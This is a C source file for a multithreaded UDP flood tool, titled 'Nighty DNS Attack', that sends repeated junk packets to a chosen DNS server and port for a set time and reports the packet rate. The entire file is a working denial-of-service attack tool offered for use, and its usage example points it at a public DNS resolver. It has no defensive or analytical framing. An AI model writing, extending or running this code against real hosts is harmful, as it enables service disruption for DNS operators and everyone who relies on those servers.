#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <pthread.h>
#include <time.h>
#include <sys/ioctl.h>
#include <net/if.h>
#include <linux/if_ether.h>

typedef struct {
    char *dns_server;
    int port;
    int packet_size;
    int duration;
    int thread_id;
    unsigned long *packet_count;
} thread_args_t;

// Function to center text
char* center_text(const char *text, int width) {
    int padding = (width - strlen(text)) / 2;
    if (padding < 0) padding = 0;
    
    char *result = malloc(width + 1);
    if (!result) return NULL;
    
    memset(result, ' ', width);
    result[width] = '\0';
    
    strncpy(result + padding, text, strlen(text));
    return result;
}

void print_attack_details(const char *dns_server, int port, int packet_size, int duration, int thread_count) {
    struct winsize w;
    ioctl(STDOUT_FILENO, TIOCGWINSZ, &w);
    int width = w.ws_col > 0 ? w.ws_col : 80;
    
    printf("\033[2J\033[H");
    
    char *centered;
    
    centered = center_text("Nighty DNS Attack Details", width);
    printf("%s\n", centered);
    free(centered);
    
    
    char buffer[256];
    snprintf(buffer, sizeof(buffer), "DNS Server: %s", dns_server);
    centered = center_text(buffer, width);
    printf("%s\n", centered);
    free(centered);
    
    snprintf(buffer, sizeof(buffer), "Port: %d", port);
    centered = center_text(buffer, width);
    printf("%s\n", centered);
    free(centered);
    
    snprintf(buffer, sizeof(buffer), "Size: %d bytes", packet_size);
    centered = center_text(buffer, width);
    printf("%s\n", centered);
    free(centered);
    
    snprintf(buffer, sizeof(buffer), "Duration: %d seconds", duration);
    centered = center_text(buffer, width);
    printf("%s\n", centered);
    free(centered);
    
    snprintf(buffer, sizeof(buffer), "Threads: %d", thread_count);
    centered = center_text(buffer, width);
    printf("%s\n", centered);
    free(centered);
    
    centered = center_text("Method: DNS Flood", width);
    printf("%s\n", centered);
    free(centered);
    
    printf("\n");
}

void* send_packets(void *arg) {
    thread_args_t *args = (thread_args_t *)arg;
    
    int sockfd = socket(AF_INET, SOCK_DGRAM, 0);
    if (sockfd < 0) {
        perror("Socket creation failed");
        return NULL;
    }
    
    struct sockaddr_in server_addr;
    memset(&server_addr, 0, sizeof(server_addr));
    server_addr.sin_family = AF_INET;
    server_addr.sin_port = htons(args->port);
    inet_pton(AF_INET, args->dns_server, &server_addr.sin_addr);
    
    char *packet = malloc(args->packet_size);
    if (!packet) {
        close(sockfd);
        return NULL;
    }
    memset(packet, 'A', args->packet_size);
    
    time_t start_time = time(NULL);
    time_t end_time = start_time + args->duration;
    
    while (time(NULL) < end_time) {
        if (sendto(sockfd, packet, args->packet_size, 0, 
                  (struct sockaddr*)&server_addr, sizeof(server_addr)) > 0) {
            __sync_fetch_and_add(args->packet_count, 1);
        }
    }
    
    free(packet);
    close(sockfd);
    return NULL;
}

int main(int argc, char *argv[]) {
    if (argc < 5) {
        printf("Usage: %s <dns_server> <port> <packet_size> <duration> [thread_count]\n", argv[0]);
        printf("Example: %s 8.8.8.8 53 512 60 10\n", argv[0]);
        return 1;
    }
    
    char *dns_server = argv[1];
    int port = atoi(argv[2]);
    int packet_size = atoi(argv[3]);
    int duration = atoi(argv[4]);
    int thread_count = (argc > 5) ? atoi(argv[5]) : 1;
    
    if (thread_count <= 0) thread_count = 1;
    
    print_attack_details(dns_server, port, packet_size, duration, thread_count);
    
    pthread_t *threads = malloc(thread_count * sizeof(pthread_t));
    thread_args_t *thread_args = malloc(thread_count * sizeof(thread_args_t));
    unsigned long total_packets = 0;
    
    if (!threads || !thread_args) {
        printf("Memory allocation failed\n");
        return 1;
    }
    
    printf("Starting attack with %d threads...\n", thread_count);
    
    for (int i = 0; i < thread_count; i++) {
        thread_args[i].dns_server = dns_server;
        thread_args[i].port = port;
        thread_args[i].packet_size = packet_size;
        thread_args[i].duration = duration;
        thread_args[i].thread_id = i;
        thread_args[i].packet_count = &total_packets;
        
        if (pthread_create(&threads[i], NULL, send_packets, &thread_args[i]) != 0) {
            perror("Thread creation failed");
            break;
        }
    }
    
    for (int i = 0; i < thread_count; i++) {
        pthread_join(threads[i], NULL);
    }
    
    printf("\nAttack completed!\n");
    printf("Total packets sent: %lu\n", total_packets);
    printf("Packets per second: %.2f\n", (float)total_packets / duration);
    
    free(threads);
    free(thread_args);
    
    return 0;
}